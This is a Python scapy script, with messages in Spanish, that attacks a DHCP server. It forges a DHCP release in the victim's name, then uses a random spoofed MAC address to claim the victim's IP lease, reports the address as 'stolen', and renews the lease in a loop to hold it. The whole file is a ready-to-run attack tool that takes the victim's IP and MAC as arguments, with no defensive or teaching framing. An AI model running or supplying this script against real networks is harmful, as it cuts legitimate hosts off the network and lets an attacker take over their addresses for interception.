#!/usr/bin/env python3
from scapy.all import *
import random, time, argparse

p = argparse.ArgumentParser()
p.add_argument("-i", "--iface", default="eth0")
p.add_argument("-s", "--server", default="10.0.10.1")
p.add_argument("--victim-ip", required=True)
p.add_argument("--victim-mac", required=True)
a = p.parse_args()

iface = a.iface
server_ip = a.server
server_mac = getmacbyip(server_ip)
victima_ip = a.victim_ip
victima_mac = a.victim_mac.lower()

ladron_mac = "02:%02x:%02x:%02x:%02x:%02x" % tuple(random.randint(0,255) for _ in range(5))
ladron_xid = random.randint(1, 0xffffffff)

def es_del_server(pkt, xid, tipo):
    return (pkt.haslayer(DHCP) and pkt[BOOTP].xid == xid
            and pkt[DHCP].options[0][1] == tipo
            and pkt.haslayer(IP) and pkt[IP].src == server_ip)

def enviar_y_esperar(pkt, xid, tipo, timeout=3):
    res = sniff(iface=iface, timeout=timeout, count=1,
                filter="udp and (port 67 or port 68)",
                lfilter=lambda p: es_del_server(p, xid, tipo),
                started_callback=lambda: sendp(pkt, iface=iface, verbose=False))
    return res[0] if res else None

release = (Ether(src=victima_mac, dst=server_mac)
           / IP(src=victima_ip, dst=server_ip)
           / UDP(sport=68, dport=67)
           / BOOTP(chaddr=mac2str(victima_mac), ciaddr=victima_ip, xid=random.randint(1,0xffffffff))
           / DHCP(options=[("message-type","release"),("server_id",server_ip),"end"]))
sendp(release, iface=iface, verbose=False)
print(f"[*] RELEASE de {victima_ip} enviado")
time.sleep(0.3)

discover = (Ether(src=ladron_mac, dst="ff:ff:ff:ff:ff:ff")
            / IP(src="0.0.0.0", dst="255.255.255.255")
            / UDP(sport=68, dport=67)
            / BOOTP(chaddr=mac2str(ladron_mac), xid=ladron_xid, flags=0x8000)
            / DHCP(options=[("message-type","discover"),("requested_addr", victima_ip),"end"]))
offer = enviar_y_esperar(discover, ladron_xid, 2)
if not offer:
    print("[-] el server no ofrecio nada, reintentá")
    exit()

request = (Ether(src=ladron_mac, dst="ff:ff:ff:ff:ff:ff")
           / IP(src="0.0.0.0", dst="255.255.255.255")
           / UDP(sport=68, dport=67)
           / BOOTP(chaddr=mac2str(ladron_mac), xid=ladron_xid, flags=0x8000)
           / DHCP(options=[("message-type","request"),
                            ("requested_addr", offer[BOOTP].yiaddr),
                            ("server_id", server_ip),"end"]))
ack = enviar_y_esperar(request, ladron_xid, 5)
if ack and ack[BOOTP].yiaddr == victima_ip:
    print(f"[+] ROBADA: {victima_ip} atada a {ladron_mac}")
else:
    got = ack[BOOTP].yiaddr if ack else "nada"
    print(f"[-] no quedo atada a {victima_ip} (dio {got}), reintentá")
    exit()

print("[*] sosteniendo, Ctrl+C para cortar")
try:
    while True:
        time.sleep(40)
        ren = (Ether(src=ladron_mac, dst=server_mac)
               / IP(src=victima_ip, dst=server_ip)
               / UDP(sport=68, dport=67)
               / BOOTP(chaddr=mac2str(ladron_mac), ciaddr=victima_ip, xid=ladron_xid)
               / DHCP(options=[("message-type","request"),("server_id",server_ip),"end"]))
        sendp(ren, iface=iface, verbose=False)
        print(f"[~] {victima_ip} renovada")
except KeyboardInterrupt:
    pass
